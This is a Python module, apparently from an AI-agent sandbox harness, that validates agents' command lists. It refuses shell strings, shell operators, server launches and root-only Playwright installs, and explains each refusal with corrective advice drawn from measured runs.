    # test round and at release (`file_kinds.is_scratch`). "Remove it" was
    # followed for a few: one run left twelve `tmp-*` probes and one
    # `src/import-ui.mjs`, and only the last - named like the product - would
    # have shipped.
    return (
        "it can execute arbitrary code. Put the code in a file inside the "
        "project folder named `tmp-<what it checks>` with the language's own "
        "extension, and run the file. A file named so is a throwaway the "
        "harness removes before the next test round and at release, so it "
        "never ships; any other name is taken for part of the product."
        + _what_that_snippet_was_reading(argv, repo_root)
    )


#: What joins commands, or sends one's output elsewhere, in a shell's command line.
_SHELL_JOINS = ("&&", "||", ";", "|", ">", "<", "$(", "`")


def _a_command_line_in_one_string(argv: list[str], permitted: Sequence[str], role_name: str,
                                  repo_root: str | Path | None = None) -> str:
    """Why a whole command line as the first item is refused, and what to send instead.

    The program was the line's last path part: `cd /workspace/app && cat
    app/routes.py | head -50` was refused as "'routes.py | head -50' is not
    permitted", with the list of permitted programs. Measured on one run: a
    fixer sent eight such lines in a minute, each told a different fragment of
    its own line was not permitted, and none that there is no shell.
    """
    line = argv[0]
    first_word = os.path.basename(line.split()[0])
    joined = any(mark in line for mark in _SHELL_JOINS)
    message = (
        f"'{line[:120]}' is a whole command line in one string. There is no shell here, so nothing splits it "
        "or runs its parts: send one program per call, the program name as the first item of `command` and "
        "each argument as its own item."
    )
    if joined:
        message += (" Commands joined with `&&`, `||`, `;` or `|`, and redirections, are separate calls - or "
                    "one script file, run as one command.")
    if first_word == "cd":
        message += " To run a command in a folder, give the folder as `working_directory`; `cd` is not a program."
    elif first_word not in permitted:
        message += (f" '{first_word}' is not permitted for role '{role_name}' either."
                    f"{_what_to_do_instead(first_word, [*line.split(), *argv[1:]])} "
                    f"{_what_can_actually_run(permitted, repo_root)}")
    elif not joined:
        message += f" '{first_word}' is permitted - send {[first_word, *line.split()[1:], *argv[1:]]!r}."
    return message


_NOT_THE_WORKSPACE_S_CODE = {".venv", "venv", "node_modules", "site-packages", ".git", "__pycache__"}


def _the_workspace_s_own_module(module: str, repo_root: str | Path | None) -> bool:
    """Whether `python -m <module>` runs the product's own code: a package or module file in the workspace.

    Running one of the workspace's own files is allowed (`-c` is refused with "put the code in a file inside the
    workspace"), and `-m` on the product's own package is the same code. Measured on one release: every contract line
    of a command-line tool was `python -m <its package> ...`, refused, so none was checked. Never a module found only
    in an installed environment.
    """
    top = (module or "").split(".")[0]
    if not top.isidentifier() or repo_root is None:
        return False
    root = Path(repo_root)
    for base in (root, *(p for p in root.iterdir() if p.is_dir() and p.name not in _NOT_THE_WORKSPACE_S_CODE)) if root.is_dir() else ():
        if (base / top / "__init__.py").is_file() or (base / top / "__main__.py").is_file() or (base / f"{top}.py").is_file():
            return True
    return False


def validate_command(
    command: Sequence[str], role_name: str, repo_root: str | Path | None = None
) -> list[str]:
    """Return the validated argv, or raise CommandNotAllowed."""
    if isinstance(command, str):
        raise CommandNotAllowed(
            "Commands must be given as a list of arguments, e.g. [\"npm\", \"install\"]. "
            "A single string would require a shell, which is not available."
        )
    argv = [str(part) for part in command]
    if not argv:
        raise CommandNotAllowed("Command cannot be empty.")

    permitted = allowed_executables(role_name, repo_root)
    if len(argv[0].split()) > 1:
        raise CommandNotAllowed(_a_command_line_in_one_string(argv, permitted, role_name, repo_root))
    # Before any check of a permitted program's arguments: a shell line split
    # into items - `["python", "-m", "uvicorn", ..., "&&", ...]` - was answered
    # about the module `-m` names, and its operator never mentioned. A program
    # not permitted (`cd`, a builtin) keeps its own refusal below.
    operator = _uses_a_shell_operator(argv) if os.path.basename(argv[0]) in permitted else None
    if operator is not None:
        raise CommandNotAllowed(
            f"'{operator}' is a shell operator and there is no shell here, so it "
            f"would be passed to '{os.path.basename(argv[0])}' as an ordinary "
            "argument. The command would run, exit successfully and not do what "
            "you meant - a redirect writes no file, a pipe feeds nothing. "
            "To create or change a file use write_artifact or edit_artifact; to "
            "use the output of one command in another, run them separately and "
            "read the result."
        )

    executable = os.path.basename(argv[0])

    if executable not in permitted:
        # A whole command line packed into the first element is not a missing
        # permission, and saying so sends the agent looking for the wrong fix.
        # Measured on one run: `["wc -l", "todo-app/style.css"]` was
        # answered with "'wc -l' is not permitted ... Allowed: ..., wc, ..." -
        # a refusal that lists the very program it is refusing. Three calls
        # went that way across two roles.
        # A setting written before the program (`NAME=value npx ...`): said first, with the program to send, not
        # after "is not permitted" and the list of programs. Measured on one medium run: thirteen calls set a
        # browser folder that way, each read the refusal as "pick another program", and tried another folder.
        assignments = 0
        while assignments < len(argv) and AN_ASSIGNMENT.match(str(argv[assignments])):
            assignments += 1
        if assignments and assignments < len(argv):
            program = os.path.basename(str(argv[assignments]))
            raise CommandNotAllowed(
                f"{ASSIGNMENT_ADVICE} Send the program first, without the setting"
                + (f": {[*argv[assignments:]]!r}." if program in permitted else
                   f" - though '{program}' is not permitted for role '{role_name}' either. "
                   f"{_what_can_actually_run(permitted, repo_root)}")
                + " What this environment already provides (installed tools, browsers, runtimes) needs no setting."
            )
        first_word = os.path.basename(argv[0].split()[0]) if argv[0].split() else ""
        if len(argv[0].split()) > 1 and first_word in permitted:
            rest = argv[0].split()[1:]
            corrected = [first_word, *rest, *argv[1:]]
            raise CommandNotAllowed(
                f"'{argv[0]}' is one string holding a program and its arguments. "
                "There is no shell here, so nothing splits it: the first item of "
                "`command` must be the program name on its own, with every "
                "argument as its own item. "
                f"'{first_word}' is permitted - send {corrected!r}."
            )
        raise CommandNotAllowed(
            f"'{executable}' is not permitted for role '{role_name}'."
            f"{_what_to_do_instead(executable, argv)} "
            f"{_what_can_actually_run(permitted, repo_root)}"
        )

    forbidden = _FORBIDDEN_ARGS.get(executable, frozenset())
    for index, arg in enumerate(argv[1:], start=1):
        if arg in forbidden:
            raise CommandNotAllowed(
                f"'{executable} {arg}' is not permitted: "
                + _what_to_do_with_that_argument(executable, argv, repo_root, permitted)
            )
        if arg == "-m" and executable in {"python", "python3"}:
            module = argv[index + 1] if index + 1 < len(argv) else ""
            from app.stacks.languages import checking_modules

            allowed = _ALLOWED_PYTHON_MODULES | checking_modules(executable)
            if module not in allowed and not _the_workspace_s_own_module(module, repo_root):
                raise CommandNotAllowed(
                    f"'{executable} -m {module}' is not permitted: it can execute arbitrary code. "
                    f"Allowed modules: {', '.join(sorted(allowed))}."
                )

    code_to_check = _code_given_to_node_check(argv)
    if code_to_check is not None:
        raise CommandNotAllowed(code_to_check)

    unparseable = _checks_a_file_node_cannot_parse(argv)
    if unparseable is not None:
        raise CommandNotAllowed(
            f"`node --check` cannot read '{unparseable}': node decides how to parse "
            "a file from its extension and only handles .js, .mjs and .cjs, so this "
            "fails before it reads the file and will fail however the file is "
            "edited. There is no syntax checker for this kind of file in this "
            "environment - read it back with read_file if you want to confirm what "
            "it contains."
        )

    directory = _a_directory_given_to_node_test(argv, repo_root)
    if directory is not None:
        base = directory.rstrip("/").removeprefix("./")
        pattern = "**/*.test.js" if base in {"", "."} else f"{base}/**/*.test.js"
        corrected = [pattern if part == directory else part for part in argv]
        raise CommandNotAllowed(
            f"`node --test {directory}` runs no test on the Node here: it loads a "
            "directory argument as a module and fails before any test starts (\"Could "
            "not find\", ERR_UNSUPPORTED_DIR_IMPORT). Give it the test files, or a "
            f"pattern Node expands itself - send {corrected!r}. In a package.json "
            f"script, quote the pattern: `node --test '{pattern}'`."
        )

    root_install = _needs_root_the_sandbox_will_not_give(argv)
    if root_install is not None:
        raise CommandNotAllowed(root_install)

    server = _starts_a_server(argv) or _a_script_that_serves(argv, repo_root)
    if server:
        raise CommandNotAllowed(
            f"'{server}' is not permitted: it runs until it is stopped, and "
            "nothing here will stop it, so this call would sit until the "
            "timeout and return nothing."
            + _how_to_serve_the_page_instead(str(repo_root or ""))
        )
    return argv


#: Playwright subcommands that install *system* packages rather than browsers.
#: `install-deps` is the documented one; `install --with-deps` is the same thing
#: reached through a flag.
_ROOT_INSTALL_SUBCOMMANDS = frozenset({"install-deps"})


def _needs_root_the_sandbox_will_not_give(argv: list[str]) -> str | None:
    """Refuse a command whose only job is to `apt-get install` as root.

    Measured live on this deployment on 2026-09-21. `specialist_ui_ux_2` ran
    `npx playwright install-deps chromium` and got::

        Installing dependencies...
        Switching to root user to install dependencies...
        Failed to install browser dependencies
        Error: Installation process exited with code: 1
        stderr: Password: su: Authentication failure

    Three things are wrong with letting that through, and the third is the one
    that matters.

    It cannot succeed. The runtime image runs as `appuser` deliberately - the
    whole compose stack is written to avoid root - so a command that shells out
    to `su` will fail here every time, whatever the agent changes about it.

    It is not needed. The Dockerfile already installs the browser system
    libraries, for a reason it records: one run spent all three of its
    remediation attempts on "Playwright regression tests fail due to missing
    system library libglib-2.0.so.0". They are present; nothing is missing.

    And the error it returns points the wrong way. `su: Authentication failure`
    reads as a credentials problem, so an agent's next move is to try again with
    `sudo`, or to give up on browser tests entirely and delete the suite that
    was about to pass. The Playwright e2e tests in this very run went on to pass
    twenty assertions once the agent stopped trying to install dependencies it
    already had. A refusal that says so costs one tool call; the confusion costs
    a stage.

    `install` itself is untouched: it is a no-op against the image's cache,
    returns instantly, and refusing it would teach the agent to distrust a
    command that works.
    """
    parts = [os.path.basename(str(part)) for part in argv]
    if not any(part == "playwright" for part in parts):
        return None

    asks_for_deps = any(part in _ROOT_INSTALL_SUBCOMMANDS for part in parts) or (
        "install" in parts and "--with-deps" in parts
    )
    if not asks_for_deps:
        return None

    return (
        "`playwright install-deps` installs system packages as root, and this "
        "container runs as an unprivileged user - it will fail with "
        "`su: Authentication failure` however it is phrased, and that message is "
        "about `su`, not about anything you can fix.\n\n"
        "You do not need it. The browser and its system libraries are already in "
        "this image. Run your tests directly: `npx playwright test`. If a browser "
        "binary is genuinely missing, `npx playwright install chromium` is "
        "permitted and returns immediately against the image's cache."
    )


#: Commands whose whole purpose is to keep running. A static file server is
#: the one agents reach for: they want to "open the page", and there is no
#: browser here to open it with, so the server serves nobody until the timeout
#: kills it. Measured across the stored runs - every one of these is a 120s
#: wait that returned nothing:
#:
#:   One run  npx serve . -p 8000        specialist_testing_1
#:   one run  npx serve -p 8000          specialist_testing_1 (retried)
#:   one run  npx http-server -p 8765    specialist_ui_ux_0
#:   one run  npx --yes serve -p 3000    specialist_ui_ux_0 (retried)
#:
#: Half of all command timeouts on record. A refusal costs nothing and says
#: what to do instead; a timeout costs two minutes and says nothing. This is
#: the shape of the `node -e` refusal above, which works.
#: Words that name a long-running server, in any ecosystem.
#:
#: This was seven names, all JavaScript, plus two Python modules. Every other
#: way of starting a server - `rails server`, `flask run`, `uvicorn`,
#: `dotnet run`, `php -S`, `mix phx.server`, `ng serve` - ran until the
#: timeout and returned nothing, and the agent then retried it. That is the
#: pattern that cost one run, and the timeout scaling added on
#: 2026-09-19 makes it cost more: on a Rust or Java stack the same hang now
#: waits several times as long before saying anything.
#:
#: Matched on any argument rather than on argv[0], because these arrive as
#: `npx serve`, `python -m uvicorn`, `bundle exec rails server` - the server's
#: name is rarely the executable.
_SERVER_COMMANDS = frozenset(
    {
        # JavaScript and TypeScript.
        "serve", "http-server", "live-server", "browser-sync",
        "webpack-dev-server", "vite", "nodemon", "next", "nuxt", "astro",
        "remix", "ng", "parcel", "webpack", "turbo",
        # Python.
        "uvicorn", "gunicorn", "hypercorn", "daphne", "waitress-serve",
        "runserver", "flask", "fastapi",
        # Ruby.
        "rails", "puma", "unicorn", "thin", "webrick", "jekyll",
        # PHP, Elixir, Go, Rust, Java, .NET.
        "phx.server", "watch", "air", "realize",
        "spring-boot:run", "quarkus:dev", "bootRun",
        # Generic.
        "dev", "start",
    }
)

#: `python3 -m http.server`, the same idea reached through `-m`.
_SERVER_MODULES = frozenset({
    "http.server", "SimpleHTTPServer", "uvicorn", "gunicorn", "flask",
    "hypercorn", "waitress", "daphne",
})

#: Subcommands that make an otherwise-ambiguous executable a server. `rails`
#: alone might be `rails --version`; `rails server` is not. Keyed so that a
#: generic word like `dev` or `start` only counts after a runner that has one.
_SERVER_SUBCOMMANDS: dict[str, frozenset[str]] = {
    "rails": frozenset({"server", "s"}),
    "flask": frozenset({"run"}),
    "php": frozenset({"-S"}),
    "dotnet": frozenset({"run", "watch"}),
    "mix": frozenset({"phx.server"}),
    "ng": frozenset({"serve"}),
    "npm": frozenset({"start", "dev"}),
    "yarn": frozenset({"start", "dev"}),
    "pnpm": frozenset({"start", "dev"}),
    "deno": frozenset({"task"}),
    "manage.py": frozenset({"runserver"}),
}


#: Extensions `node` will parse as JavaScript. Anything else makes it throw
#: ERR_UNKNOWN_FILE_EXTENSION before it reads a byte of the file.
_JAVASCRIPT_SUFFIXES = frozenset({".js", ".mjs", ".cjs"})


#: Shell operators that arrive as ordinary arguments because there is no shell.
#: Each one means the command does something other than what was intended, and
#: in the redirection cases it means the command quietly does nothing at all.
_SHELL_OPERATORS = frozenset({">", ">>", "<", "<<", "|", "||", "&&", ";", "&", "2>", "&>"})


def _uses_a_shell_operator(argv: Sequence[str]) -> str | None:
    """The shell operator in this argv, or None.

    `["echo", "export {};", ">", "app.js"]` runs `echo` with three arguments.
    It prints them, exits 0, and writes nothing - so the agent is told its
    command succeeded and believes the file exists.

    Measured on one run: `specialist_backend_2` did exactly that twice,
    for `app.js` and `simple-to-do-list-app/app.js`. Both "succeeded". Neither
    file was written.

    A silent no-op reported as success is the worst shape a tool result can
    have - the codebase has paid for it before, in a write that returned
    "edited" without editing and a read that digested the wrong string. This
    one arrives with an exit code of zero, which is the most convincing lie
    available.
    """
    for part in argv[1:]:
        if str(part).strip() in _SHELL_OPERATORS:
            return str(part).strip()
    return None


#: Characters a command-line code snippet has and a file path does not.
_CODE_NOT_A_PATH = re.compile(r"""[()'"`;{}]""")
_A_SCRIPT_IT_NAMES = re.compile(r"""['"`]((?:\.{1,2}/)?[\w./-]+\.(?:m|c)?js)['"`]""")


def _code_given_to_node_check(argv: Sequence[str]) -> str | None:
    """Why `node --check <code>` cannot work, or None when it names files.

    `--check` parses the file it is given. Measured on one run: a fix stage ran
    `node -c "require('./src/main.js')"`, and the refusal for a file node
    cannot parse answered - the "extension" of that snippet being `.js')` -
    that there is no syntax checker for this kind of file here. There is one,
    for the very file the snippet names.
    """
    parts = [str(part) for part in argv]
    if not parts or os.path.basename(parts[0]) != "node":
        return None
    if not any(p in {"--check", "-c"} for p in parts[1:]):
        return None
    code = next(
        (part for part in parts[1:] if not part.startswith("-") and _CODE_NOT_A_PATH.search(part)),
        None,
    )
    if code is None:
        return None
    named = _A_SCRIPT_IT_NAMES.search(code)
    instead = (
        f" To check '{named.group(1)}', send ['node', '--check', "
        f"'{os.path.normpath(named.group(1))}'] from the directory it is in."
        if named
        else " Send the path of the file to check."
    )
    return (
        f"`node --check` parses a file, and '{code}' is code, not a file's path: "
        f"node would look for a file of that name.{instead}"
    )


def _checks_a_file_node_cannot_parse(argv: Sequence[str]) -> str | None:
    """The non-JavaScript file this `node --check` would refuse, or None.

    `node --check style.css` fails with ERR_UNKNOWN_FILE_EXTENSION, and it
    fails for what the file *is*, not for what it contains - so no edit to the
    CSS, or to anything else, will ever make it pass. That puts it in the same
    class as a policy refusal rather than an ordinary failure, and the
    write-gated "you already tried this" note is silent on it by design.

    Measured on one run: `specialist_ui_ux_0` ran the identical
    `node --check task-manager/style.css` twice, two minutes apart, editing
    files in between - so the gate correctly saw a changed workspace and said
    nothing, twice, about a command that could not work either time.

    Checked on the extension rather than the error text, because node decides
    on the extension too.
    """
    parts = [str(part) for part in argv]
    if not parts or os.path.basename(parts[0]) != "node":
        return None
    if not any(p in {"--check", "-c"} for p in parts[1:]):
        return None
    for part in parts[1:]:
        if part.startswith("-"):
            continue
        suffix = os.path.splitext(part)[1].lower()
        if suffix and suffix not in _JAVASCRIPT_SUFFIXES:
            return part
    return None


#: `node` flags whose value follows as the next argument, so it is not a path.
_NODE_FLAGS_WITH_A_VALUE = frozenset({
    "--test-reporter", "--test-reporter-destination", "--test-name-pattern",
    "--test-skip-pattern", "--test-concurrency", "--test-timeout", "--test-shard",
    "--test-coverage-include", "--test-coverage-exclude", "--import", "--require",
    "-r", "--loader", "--experimental-loader", "--env-file", "--conditions", "-C",
})


def _a_directory_given_to_node_test(argv: Sequence[str], repo_root: str | Path | None) -> str | None:
    """The directory this `node --test` is given, or None.

    Node 20 searched a directory argument for test files. The Node here does
    not: measured in the run image on Node 24.21, `node --test ./` stops at
    "Could not find './'", and `node --test tests/` loads the directory as a
    module and reports one failed test, ERR_UNSUPPORTED_DIR_IMPORT - none of
    the suite's own tests run, however they are written. The harness's own
    packs named `tests/` until the image moved on, and each failed its smoke
    test that way.

    A trailing `/`, `.`, or a name with no extension that is a directory in
    the workspace or the project. A pattern (`tests/**/*.test.js`) is what
    Node expands itself, and a flag's value is not a path.
    """
    parts = [str(part) for part in argv]
    if not parts or os.path.basename(parts[0]) != "node" or "--test" not in parts[1:]:
        return None
    after = parts[parts.index("--test") + 1 :]
    skip = False
    for part in after:
        if skip:
            skip = False
            continue
        if part.startswith("-"):
            skip = part in _NODE_FLAGS_WITH_A_VALUE
            continue
        if re.search(r"[*?\[{]", part):
            continue
        if part.endswith("/") or part in {".", ".."}:
            return part
        if os.path.splitext(part)[1] or repo_root is None:
            continue
        root = Path(repo_root)
        candidates = [root / part]
        try:
            project = (root / ".project-directory").read_text(encoding="utf-8").strip()
        except OSError:
            project = ""
        if project:
            candidates.append(root / project / part)
        if any(candidate.is_dir() for candidate in candidates):
            return part
    return None


def _how_to_serve_the_page_instead(repo_root: str) -> str:
    """What to do with a page in this workspace, given what it has installed.

    The refusal above is right that a foreground server would sit until the
    timeout. Its second half was wrong wherever it mattered most: "There is
    also no browser to open the page with. To check the page, read the files
    and assert on them from a test."

    Both halves are false in a workspace with Playwright, which is the
    workspace the harness's own checks push every UI product toward. Measured
    on one run: `npx serve -p 3000 --cors` was refused with that sentence
    sixteen times, while the same run's `playwright.config.ts` carried
    `webServer: { command: 'npx serve .' }`, started it, logged "Accepting
    connections at http://localhost:3000" and ran 34 browser tests with real
    passes and failures. The same program, in the same container, refused to
    the agent and granted to the test runner.

    The advice was worse than the false fact. "Read the files and assert on
    them from a test" describes the hand-built DOM that `a_dom_built_by_hand`
    notes and `_refuse_a_hand_built_dom_again` refuses - one part of the
    harness telling a stage to do what another part stops it doing.

    A project a stack pack scaffolded has that configuration already, kept by
    the harness: telling a stage to write one sent one run's stages back to the
    refused command 101 times. There, the answer is the pack's own command.
    """
    try:
        from app.stacks.contract import read as the_contract

        record = the_contract(repo_root)
    except Exception:  # noqa: BLE001 - no contract, no pack-specific answer
        record = None
    if record and record.get("acceptance_test"):
        command = " ".join(str(part) for part in record.get("acceptance_test") or [])
        project = record.get("project") or "the project directory"
        evidence = record.get("evidence_dir") or ""
        return (
            f" This project's acceptance configuration already starts the product: "
            f"`{command}` in `{project}/` serves it, runs the tests against it and stops "
            f"it again. To look at one criterion, run it alone - "
            f"`{command} -- -g \"AC-3\"` - and read what it prints"
            + (f"; a screenshot of every test is kept under `{project}/{evidence}/`" if evidence else "")
            + ". Starting the server yourself is refused every time, so do not try again."
        )
    if _any_manifest_declares_a_browser_runner(repo_root):
        return (
            " A browser runner is installed here and browsers do run: start "
            "the server from Playwright instead of from this tool, with "
            "`webServer: { command: '...', url: '...' }` in "
            "`playwright.config.ts`. Playwright starts it, waits for the url, "
            "runs the tests against it and stops it afterwards, which is the "
            "one shape of this that finishes. Do not replace the browser test "
            "with a hand-written `global.document`; that is refused elsewhere."
        )
    return (
        " There is no browser here to open the page with either. To check the "
        "page, import the module and call it from a test - or install a "
        "browser runner (`npm install -D @playwright/test`) and let its "
        "`webServer` start the server for you, which is the supported way to "
        "serve a page in this sandbox."
    )


#: Programs that look something up and exit. No argument can make one of these
#: run forever, so a server's name among their arguments is a subject, not a
#: command - `which serve` asks where `serve` is, it does not start it.
#:
#: `tail` is deliberately absent: `tail -f` does run until it is stopped.
_ONLY_INSPECTS = frozenset({
    "which", "type", "whereis", "command", "ls", "cat", "head", "grep", "egrep",
    "fgrep", "rg", "find", "wc", "stat", "file", "echo", "test", "diff", "cmp",
    "sort", "uniq", "basename", "dirname", "realpath", "readlink", "du", "df",
    "tree", "pwd", "printenv", "env",
})

#: A package manager's subcommands that only look a package up, by tool: the
#: words after them are package names, never a server to start. Measured on a
#: gate run: `python -m pip show fastapi starlette` was refused twice as a
#: server that "runs until it is stopped", because `fastapi` is also the name
#: of a server command.
_PACKAGE_LOOKUPS: dict[str, frozenset[str]] = {
    "pip": frozenset({"show", "list", "freeze", "index", "check", "inspect", "download", "search", "help"}),
    "pip3": frozenset({"show", "list", "freeze", "index", "check", "inspect", "download", "search", "help"}),
    "npm": frozenset({"view", "info", "show", "ls", "list", "outdated", "explain", "why", "search", "audit"}),
    "pnpm": frozenset({"ls", "list", "why", "outdated", "info", "view", "audit"}),
    "yarn": frozenset({"info", "list", "why", "outdated", "audit"}),
    "cargo": frozenset({"tree", "search", "metadata"}),
    "go": frozenset({"list", "doc", "version", "env"}),
    "gem": frozenset({"list", "info", "search", "which"}),
    "composer": frozenset({"show", "info", "outdated", "why", "depends"}),
}


def _a_package_lookup(parts: Sequence[str]) -> bool:
    """Whether this command asks a package manager about packages, rather than running anything."""
    return any(
        part in _PACKAGE_LOOKUPS and parts[index + 1] in _PACKAGE_LOOKUPS[part]
        for index, part in enumerate(parts[:-1])
    )


#: Runners that execute whatever follows them, so the program to judge is the
#: next word rather than the runner. `npx which serve` is still an inspection.
_DELEGATES_TO_THE_NEXT_WORD = frozenset({"npx", "bunx", "pnpx", "dlx", "exec"})


def _the_program_this_would_run(parts: Sequence[str]) -> str:
    """The program a command actually runs, past any delegating runner."""
    for part in parts:
        if part in _DELEGATES_TO_THE_NEXT_WORD or part.startswith("-"):
            continue
        if part in {"npm", "pnpm", "yarn", "bun"}:
            continue
        return part
    return parts[0] if parts else ""


#: Interpreters that run a script file named as their first argument.
_RUNS_A_SCRIPT = frozenset({"node", "python", "python3", "deno", "bun", "tsx", "ts-node"})

#: What starting an HTTP listener looks like inside a script, across the
#: languages the stack packs build in.
_SERVES = re.compile(
    r"createServer\s*\(|\.listen\s*\(\s*(?:\d|port|PORT|process\.env)|serve_forever\s*\("
    r"|uvicorn\.run\s*\(|HTTPServer\s*\(|Deno\.serve\s*\(|Bun\.serve\s*\(|\bapp\.run\s*\("
)


def _a_script_that_serves(argv: Sequence[str], repo_root: str | Path | None) -> str | None:
    """The script this command runs, when that script starts a server; else None.

    `_starts_a_server` knows server commands by name. A server can also be a
    plain script - `node scripts/serve.mjs` - which looks like any other
    program until it is read. One run's QA stage started a stack pack's own
    static server this way and the call sat until its timeout; the pack's
    acceptance configuration starts that server itself.
    """
    parts = [str(part) for part in argv]
    if not parts or os.path.basename(parts[0]) not in _RUNS_A_SCRIPT or "--test" in parts:
        return None
    script = next((part for part in parts[1:] if not part.startswith("-")), None)
    if not script or not repo_root:
        return None
    # A test may start a server and close it again; running it is not serving.
    if re.search(r"(?:^|[._/-])(?:test|tests|spec)(?:[._/-]|$)", script, re.I):
        return None
    root = Path(repo_root)
    candidates = [root / script, *(child / script for child in root.iterdir() if child.is_dir())] if root.is_dir() else []
    for candidate in candidates:
        try:
            text = candidate.read_text(encoding="utf-8", errors="replace")[:200_000] if candidate.is_file() else ""
        except OSError:
            continue
        if _SERVES.search(text) and not closes_its_own_server(text):
            return script
    return None


#: A server a script keeps in a name: `const server = app.listen(0)`, `srv = http.createServer(app)`,
#: `httpd = HTTPServer(...)`, `const s = Deno.serve(...)`.
_A_SERVER_KEPT = re.compile(
    r"\b([A-Za-z_$][\w$]*)\s*=\s*(?:await\s+)?(?:new\s+)?[\w$.]*?"
    r"(?:listen|createServer|HTTPServer|ThreadingHTTPServer|TCPServer|make_server|serve)\s*\(")
#: A script that waits for a signal to stop: what a long-running server does, whatever it closes when told.
_WAITS_FOR_A_SIGNAL = re.compile(
    r"process\.(?:on|once)\s*\(\s*['\"]SIG|\bsignal\.signal\s*\(|Deno\.addSignalListener\s*\(")


def closes_its_own_server(text: str) -> bool:
    """Whether a script that starts a server closes that server itself, waiting on no signal: it ends on its own.

    Measured on one full-stack run: seventeen calls across four stages ran a few lines that started a server on a
    free port, sent it one request, printed the answer and closed the server - each refused as a server that "runs
    until it is stopped", and two stages lost their command tool for the rest of the visit to the refusals. Such a
    script ends by itself; one that does not is held to the command's time limit like any other. A script that closes
    its server only when a signal comes is a server, and still refused.
    """
    if _WAITS_FOR_A_SIGNAL.search(text):
        return False
    names = {found.group(1) for found in _A_SERVER_KEPT.finditer(text)}
    return any(re.search(r"(?<![\w$.])" + re.escape(name) + r"\.(?:close|shutdown|server_close|stop)\s*\(", text)
               for name in names)


def _starts_a_server(argv: Sequence[str]) -> str | None:
    """The name of the server this command would start, or None.

    Matched on the argument rather than the executable because these arrive as
    `npx serve` and `npx --yes serve`, never as `serve` alone.

    That is why a program whose whole job is to look something up needed
    excluding. Measured on the stored runs: `which serve` and
    `ls -la node_modules/serve` were both refused with "it runs until it is
    stopped, and nothing here will stop it" - said about a path lookup and a
    directory listing. `grep serve package.json` and `npx which serve` do the
    same. The install carve-out below is the same shape of mistake, found
    earlier; this is the other half of it.
    """
    parts = [os.path.basename(str(part)) for part in argv]
    if _the_program_this_would_run(parts) in _ONLY_INSPECTS or _a_package_lookup(parts):
        return None
    # Installing a server is not running one. `npm install -D serve` names
    # `serve` as the package to add, and every word-matching check here sees
    # a server.
    #
    # Measured live on one run: `specialist_backend_2` was refused
    # `npm install -D serve` twice, told "it runs until it is stopped, and
    # nothing here will stop it" about a command that would have exited in
    # seconds. `serve` has been in this list since before it was widened, so
    # the false positive is older than the widening - it simply had no
    # install grammar to check against until now.
    if _a_package_this_command_would_add(argv):
        return None
    # `<runner> <subcommand>` first: it is the unambiguous form, and it lets
    # a generic word like `start` count only behind a runner that has one.
    for index, part in enumerate(parts[:-1]):
        wanted = _SERVER_SUBCOMMANDS.get(part)
        if wanted and parts[index + 1] in wanted:
            return f"{part} {parts[index + 1]}"
    for index, part in enumerate(parts):
        # The module `-m` runs is the word right after it: in `python -m pip
        # install uvicorn`, pip runs and uvicorn is only installed.
        if part in _SERVER_MODULES and index > 0 and parts[index - 1] == "-m":
            return part
        if part not in _SERVER_COMMANDS:
            continue
        # A program `_SERVER_SUBCOMMANDS` names is a server only with one of
        # those subcommands, which the loop above has already checked. Caught
        # here by its name alone, `rails test`, `ng test` and `flask db
        # upgrade` were refused as servers - a pack's own unit test command
        # among them.
        if part in _SERVER_SUBCOMMANDS:
            continue
        # A generic word is only a server behind something that takes one;
        # `npm run dev` reaches here as `dev` and is caught above, while a
        # file called `start` is not a server.
        if part in {"dev", "start", "watch"} and index == 0:
            continue
        # `vite build` and `webpack-dev-server --help` terminate; only the bare
        # invocation and an explicit `dev`/`start`/`serve` keep running.
        following = parts[index + 1 :]
        if any(f in {"build", "--help", "-h", "--version", "-v"} for f in following):
            return None
        return part
    return None


#: What to say when a command hits the wall. "Command timed out" alone tells an
#: agent nothing about why, and the commonest cause is not slowness: it is a
#: command that was never going to exit. `_SERVER_COMMANDS` refuses the ones
#: that can be recognised by name, but one run's ui specialist wrote its
#: own - `node serve-test.mjs` - and no name check can catch that.
#:
#: It used to say "there is no browser to open a page with" and "to check a page,
#: read the file and assert on its contents". Both were false wherever a browser
#: runner could be installed - which is here - and the second describes the
#: hand-built DOM another check refuses. The commonest cause it never named was
#: a test runner that watches by default: one run's `npm test` was `vitest`, ran
#: the full 300 seconds, and the fix was two words, `vitest run`. Named here
#: without naming any runner, because every ecosystem has one of these.
_TIMEOUT_ADVICE = (
    " A command that does not finish is usually one that was not meant to: a "
    "server, a watcher, or something waiting on input that will never come. "
    "A test runner that watches for changes by default never exits on its own: "
    "check the script this command runs, and use the runner's run-once mode. A "
    "server a test needs belongs in the test runner's own configuration, which "
    "starts and stops it. To check logic, import it and call it. If the command "
    "really is just slow, run the smaller part of it."
)

#: The same advice for a workspace that HAS a browser runner. The text above
#: is false there, and it was being sent to the stages most likely to need the
#: truth.
#:
#: Measured on one run. `npx playwright test` timed out and was answered
#: with "there is no browser to open a page with ... To check a page, read the
#: file and assert on its contents from a test". Seven minutes later
#: `npx playwright test --project=Desktop` ran 34 tests in this same sandbox,
#: with real passes and real failures. Browsers work here; the suite had been
#: run whole, with its web server starting, against a 120-second limit.
#:
#: The advice it replaces is worse than merely wrong. "Read the file and assert
#: on its contents from a test" is a description of the hand-built DOM that
#: `a_dom_built_by_hand` refuses, so the harness was telling a stage to do the
#: thing another part of the harness would stop it doing.
#:
#: It named `--reporter=line` as a smaller part, and one suite writer took it: the whole suite again with
#: `--reporter=line --workers=4`, to the limit a third time (LF.1589). A reporter runs every test.
_TIMEOUT_ADVICE_WITH_A_BROWSER = (
    " A command that does not finish is usually one that was not meant to: a "
    "server, a watcher, or something waiting on input that will never come. "
    "This project has a browser runner installed and browsers do run here, so "
    "the likely causes are different: the whole suite run at once against this "
    "limit, or a `webServer` that never came up. Run fewer of its tests - one "
    "project (`--project=...`), one spec file, or the tests whose names carry one "
    "criterion id (`--grep AC-1`); a reporter or a number of workers changes how "
    "they run, not how many - and check "
    "the server command separately. Do not replace the browser test with a "
    "hand-written `global.document`: that is refused elsewhere, and for good "
    "reason."
)


def _declares_a_browser_runner(manifest: Path) -> bool:
    """Whether one `package.json` brings a browser runner with it."""
    try:
        import json as _json

        declared = _json.loads(manifest.read_text(encoding="utf-8"))
    except Exception:  # noqa: BLE001 - an unreadable manifest declares nothing
        return False
    packages = {
        **(declared.get("dependencies") or {}),
        **(declared.get("devDependencies") or {}),
    }
    return "@playwright/test" in packages or "playwright" in packages


def _any_manifest_declares_a_browser_runner(repo_root: str) -> bool:
    """The same question with no working directory to start the walk from.

    `validate_command` has the workspace root and nothing else, and the
